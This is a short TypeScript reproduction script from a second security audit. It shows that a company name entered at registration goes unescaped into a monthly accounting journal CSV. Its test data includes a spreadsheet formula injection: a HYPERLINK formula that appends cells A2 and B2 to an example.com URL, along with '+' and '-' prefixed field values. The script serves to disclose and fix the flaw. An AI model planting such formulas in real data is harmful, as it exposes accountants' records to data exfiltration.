// SR (second audit, 14 December 2026): a company's name as it registered it (auth.ts:93: any text of 2 to 200
// characters) goes into Sila's monthly journal CSV for the books as it is (finance.ts journalCsv): a name that starts
// with "=" is a formula when the accountant opens the file in Excel or LibreOffice.
//   cd server && npx tsx ../docs/build/audit/2026-12-14/repro/SR/journal-csv.ts
import { journalCsv } from "../../../../../../web/src/lib/sila/finance";
const st = {
  orgs: { imp: { id: "imp", kind: "importer", name: { en: "x", ru: '=HYPERLINK("https://example.com/?"&A2&B2;"Открыть")' }, ids: { customsCode: "+7700000000" } } },
  billing: [{ id: "B-1", org: "imp", kind: "topup", rub: 1000, at: "2026-12-10T09:00:00.000Z", invoice: "INV-1", order: "-1+2" }],
  finance: undefined,
} as never;
console.log(journalCsv(st, "2026-12"));
